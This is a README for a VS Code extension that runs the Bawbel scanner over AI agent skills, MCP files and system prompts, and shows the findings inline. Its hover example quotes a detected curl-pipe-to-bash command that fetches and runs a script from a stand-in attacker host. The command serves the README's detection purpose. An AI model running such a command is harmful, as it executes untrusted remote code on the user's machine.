# Bawbel Scanner for VS Code

Shows what the [Bawbel scanner](https://github.com/bawbel/scanner) finds in the text of AI agent components, such as skills (`SKILL.md`), MCP server files and system prompts, while you edit them: squiggles on the lines, hover details with a fix hint, and the result in the status bar. The extension runs the `bawbel` command line scanner on your machine, so it needs the CLI.

[![AVE Records](https://img.shields.io/badge/AVE-records-1db894)](https://github.com/aveproject/ave)

---

## Install

1. Install the CLI:

   ```bash
   pipx install "bawbel-scanner[yara]"      # or: uv tool install "bawbel-scanner[yara]"
   ```

   The `yara` extra adds the YARA rules. [bawbel.io/docs](https://bawbel.io/docs/#install) lists other ways to install it. If the CLI is missing, the extension offers to install it with pipx or uv. It asks first, shows the exact command, and runs nothing without a yes. With neither tool it runs nothing and shows the command and a link. After an install it runs `bawbel version` and says so when YARA is not active.
2. Install this extension from the [VS Code Marketplace](https://marketplace.visualstudio.com/items?itemName=bawbel.bawbel-scanner).
3. Open a `.md`, `.yaml`, `.yml`, `.json` or `.txt` file and save it. The result is in the status bar, and each finding is a squiggle on its line.

`bawbel-scanner` 1.5.0 or later is recommended, and the extension warns once per session when the CLI is older. Scanners 1.3.0 and 1.4.0 work with less detail: 1.3.0 prints no recommendation, so there is no REVIEW or BLOCK, and the reason of a REVIEW comes from 1.5.0.

---

## What the status bar says

The status bar shows the result for the file in the active editor. Hover it for the reason.

| Status bar | What it means |
|---|---|
| `Bawbel: no findings` | The scanner reported no finding for this file (scanner 1.4.0 and later also recommends ALLOW). That is what the engines that ran found, and no more: the tooltip lists the engines that ran and the ones that did not. It does not mean that the file carries no risk. |
| `Bawbel: N finding(s)` | The scanner reported findings, and it is older than 1.4.0, so it printed no recommendation. The squiggles show them. |
| `Bawbel: REVIEW` | The scanner recommends that a person looks at the file. The tooltip gives the reason, for example an executable file next to the skill that the scanner did not read (it names the file, scanner 1.5.0 and later), or an engine that failed. When there are findings, the status bar adds their number. |
| `Bawbel: BLOCK` | The scanner recommends BLOCK. The tooltip says why, and the status bar adds the number of findings when there are any. The extension itself blocks nothing. |
| `Bawbel: scan error` | The scan failed: the scanner stopped with an error, printed something the extension cannot read, took longer than the time limit (2 minutes for a file, 30 minutes for a folder), or refused the file (a symlink, for example). The tooltip says what the scanner printed. |
| `Bawbel: not scanned` | There is no result for this file in this session, or the result is out of date: the file has unsaved changes after Ignore this line, or it changed in a burst of changes that watch mode did not scan. Results are kept in memory only, so a new session starts with every file not scanned. |
| `Bawbel: nothing to scan` | The scanner found no file it can scan in the folder you scanned, an empty folder for example. |
| `Bawbel: watching` | Watch mode is on, and this file has no result yet. |
| `Bawbel: scanning…` | A scan is running. |
| `Bawbel: installing…` | The CLI is being installed. |

REVIEW and BLOCK are the scanner's recommendation, which scanner 1.4.0 and later print. The status bar says no more than the scanner said.

---

## What it does not do

- It reports what the scanner finds in the text of a file. It does not decide whether a component can be trusted.
- `no findings` does not mean there is no risk. The scanner reports what its rules and engines recognise, and a file can say nothing that they recognise and still do harm.
- Scripts and other files next to a skill may not be read. A scan on save reads the one file, so `SKILL.md` can show `no findings` while a script next to it was not scanned. When you scan the folder, scanner 1.5.0 recommends REVIEW and names an executable file that it did not read. Older scanners do not.
- It does not run in a workspace that you have not trusted (Restricted Mode).
- It blocks nothing. BLOCK and REVIEW are the scanner's recommendation, shown as text. The extension does not stop a skill from being installed, loaded or run. It changes your files only when you ask: Ignore this line adds a comment to the open document, and Suppress writes `.bawbel-suppress.json`.

---

## Scans, engines and your data

A scan on save runs `bawbel scan <file> --format json` with no list of engines, so it runs every engine that is installed in the CLI. `bawbel version` lists them. A scan of the active file, of a folder or of the workspace, and a scan by watch mode, do the same. The LLM stage is the exception, see below.

The extension makes no network request of its own. It runs the `bawbel` command, and it opens a link in your browser when you click one. Installing the CLI with pipx or uv downloads the package, after you say yes.

The scanner has an LLM stage. It runs when the CLI has the `llm` extra installed, and `BAWBEL_LLM_MODEL` is set, or a provider API key is set, such as `ANTHROPIC_API_KEY` or `OPENAI_API_KEY`.
The stage then sends the text of the file to that provider, for each scan or report that you start with a command.
The extension switches the stage off for every scan on save and for watch mode, so no file text is sent only because you saved a file.
The text is cut to the length that `BAWBEL_LLM_MAX_CHARS` sets. `BAWBEL_LLM_ENABLED=false` stops the stage for commands too.
The extension runs the CLI with the environment that VS Code was started with, so the variables come from there.

---

## Features

- **Inline diagnostics**: red and yellow squiggles on the lines of the findings. `bawbel.failOnSeverity` sets where red starts
- **Hover details**: severity, matched text, the AVE ID when the rule has an AVE record, the AIVSS score and the OWASP tags
- **"How to fix"**: a fix hint for the rules that have one, and for the others the scanner's own description of the finding, or a general hint when it has none, labelled "Guidance"
- **Scan on save**, **scan of the active file, a folder or the workspace**, and **watch mode**
- **Report**: `Ctrl+Alt+R` (`Cmd+Alt+R` on a Mac) runs `bawbel report` on the active file and shows the result in a panel beside the editor
- **Suppression**: right-click a finding to ignore its line or to suppress it. Suppressions are saved to `.bawbel-suppress.json`, and you can commit that file to share them with your team
- **AVE record links**: click the code of a finding to open its AVE record in the browser
- **Easy setup**: the extension offers to install the CLI, as described above

---

## Commands

| Command | Shortcut | Description |
|---|---|---|
| `Bawbel: Scan Current File` | `Ctrl+Alt+B`, `Cmd+Alt+B` | Scan the active file |
| `Bawbel: Scan Workspace` | none | Scan the first workspace folder |
| `Bawbel: Scan Folder…` | none | Pick a folder to scan |
| `Bawbel: Show Report` | `Ctrl+Alt+R`, `Cmd+Alt+R` | Run `bawbel report` on the active file and show it beside the editor |
| `Bawbel: Start Watch Mode` | none | Scan a file again when the editor reports that it changed |
| `Bawbel: Stop Watch Mode` | none | Stop watch mode |
| `Bawbel: Show Suppressions` | none | List the suppressions in the Output panel |
| `Bawbel: Install / Update CLI` | none | (Re)install `bawbel-scanner[yara]` with pipx or uv, after asking. With neither tool it runs nothing and shows the command and a link |
| `Bawbel: Open AVE records` | none | Open the list of AVE records in the browser |

Right-click a **folder** in the Explorer to scan it. Right-click a **squiggle** for the quick fixes: ignore the line, suppress the finding, or open its AVE record.

---

## Scans

| What | Scans | When |
|---|---|---|
| Save | the saved file | when the file is saved, if `bawbel.scanOnSave` is on |
| Scan Current File | the active file | when you run it |
| Scan Workspace, Scan Folder… | a folder and what is below it | when you run it |
| Watch mode | each file that the editor reports as changed | in the background |

Watch mode is **off by default**. Start it from the command palette, or set `bawbel.watchMode` to `true` to start it when the extension starts.

Watch mode uses the editor's own file watcher and the normal single scan. It does not run `bawbel scan --watch`, so it needs no extra install. Changes that arrive together are grouped into one scan per file. Files below `.git`, `node_modules`, virtual environments (`.venv`, `venv`) and build folders (`build`, `dist`, `out`, `target`) are ignored, and only the extensions in `bawbel.scanExtensions` are scanned. A deleted file loses its result and its squiggles. `Bawbel: Stop Watch Mode` ends the watcher and the scans that wait for it. A saved file is scanned while watch mode is on, also when it is outside the watched scope.

When more than 20 files change at once, such as after a branch switch, watch mode scans none of them. Their old results and squiggles are removed, so the status bar shows `not scanned` for each of them, and one message gives the number of files and a button, **Scan folder**, that scans the watched folder, as the commands Scan Workspace and Scan Folder do. A scan of the whole folder is not started on its own: every save would wait behind it, and it would scan the ignored folders. Saves and commands are scanned as usual.

---

## Finding detail: hover example

Hover a squiggle to see the finding. This is the text for a real finding of scanner 1.5.0:

```
🟠 [HIGH] Shell pipe injection pattern detected

Matched: "curl http://evil.example/x.sh | bash"

How to fix:
  Remove curl|bash or similar pipe patterns. If code execution is needed, use a sandboxed tool with explicit user consent.

AVE: AVE-2026-00004  |  AIVSS: 5.9/10  |  Engine: pattern
OWASP: ASI01, ASI07
Details: https://api.aveproject.org/records/AVE-2026-00004
```

A finding of a rule that has no AVE record shows `Rule: <rule id>` in place of the `AVE:` line, has no `Details` link and no "View the record" action, and is offered the same quick fixes as any other finding.

---

## False positive suppression

Suppressions are stored in `.bawbel-suppress.json` at the workspace root. Commit this file to share suppressions with your team.

```jsonc
// .bawbel-suppress.json
[
  {
    "rule_id":        "bawbel-shell-pipe",
    "file":           "docs/examples/skill.md",
    "line":           12,
    "reason":         "documentation example: shows a bad pattern on purpose",
    "suppressed_at":  "2026-04-26T05:00:00.000Z",
    "suppressed_by":  "Ada Example <ada@example.com>"
  }
]
```

`suppressed_by` is taken from `git config user.name` and `user.email` (the workspace's, then the global ones), and failing that from the operating system user name. It uses plain git and needs no other extension.

Suppressed findings show as **faded hints**, not hidden, so they stay visible and reviewable. The count in the status bar leaves them out.

To remove a suppression: right-click the faded hint and choose **Remove suppression**.

**Ignore this line.** Right-click a finding and choose **Ignore this line** to add a comment such as `<!-- bawbel-ignore: bawbel-shell-pipe -->` at the end of its line (the form follows the file type, for example `# bawbel-ignore: ...` in a `.yaml` file). The scanner reads that comment itself and does not report the finding, and the extension filters nothing: every finding that the scanner reports is shown. The scanner reads the file on disk, so the comment counts after you save. The extension does not save the file for you and starts no scan while the file has unsaved changes: the file shows `not scanned`, and the scan on save follows when you save (if `bawbel.scanOnSave` is on). A line that only ends with the plain text `bawbel-ignore`, not in a comment, is still reported by the scanner, and shown.

**A finding with no line.** The YARA engine reports some findings with no line number. Such a finding is shown at the first line of the file, has no **Ignore this line**, and is suppressed for the whole file: **Suppress ... in this file** writes an entry with `"line": null` to `.bawbel-suppress.json`, and **Remove suppression** removes it.

---

## Configuration

| Setting | Default | Description |
|---|---|---|
| `bawbel.scanOnSave` | `true` | Scan a file when it is saved, with every engine that is installed in the CLI except the LLM stage |
| `bawbel.watchMode` | `false` | Start watch mode when the extension starts |
| `bawbel.watchScope` | `"workspace"` | What watch mode watches: `file` (the active file), `folder` (you pick one) or `workspace` |
| `bawbel.failOnSeverity` | `"high"` | The lowest severity that is shown as a red squiggle. Lower severities are yellow |
| `bawbel.scanExtensions` | `[".md", ".yaml", ".yml", ".json", ".txt"]` | The extensions that are scanned on save and by watch mode |
| `bawbel.bawbelPath` | `""` | The path of the bawbel program. Empty: look for it on the PATH, then in the places that the setting describes. Read from your user settings only |
| `bawbel.aveApiUrl` | `"https://api.aveproject.org"` | Base URL of the AVE records API. Finding links open `<base>/records/<AVE ID>`. It must be an http or https URL, or the default is used. Read from your user settings only |
| `bawbel.showStatusBar` | `true` | Show the status bar item |

---

## AVE records

The finding of a rule that has an AVE record links to it: click the code of the finding. The [AVE records](https://api.aveproject.org/records) are published by the [AVE project](https://github.com/aveproject/ave), and the link opens the record as a JSON document.

---

## Links

- [bawbel.io](https://bawbel.io)
- [Install the CLI](https://bawbel.io/docs/#install)
- [GitHub: bawbel/integrations](https://github.com/bawbel/integrations)
- [GitHub: bawbel/scanner](https://github.com/bawbel/scanner)
- [AVE project](https://github.com/aveproject/ave)
- [AVE records API](https://api.aveproject.org/records)
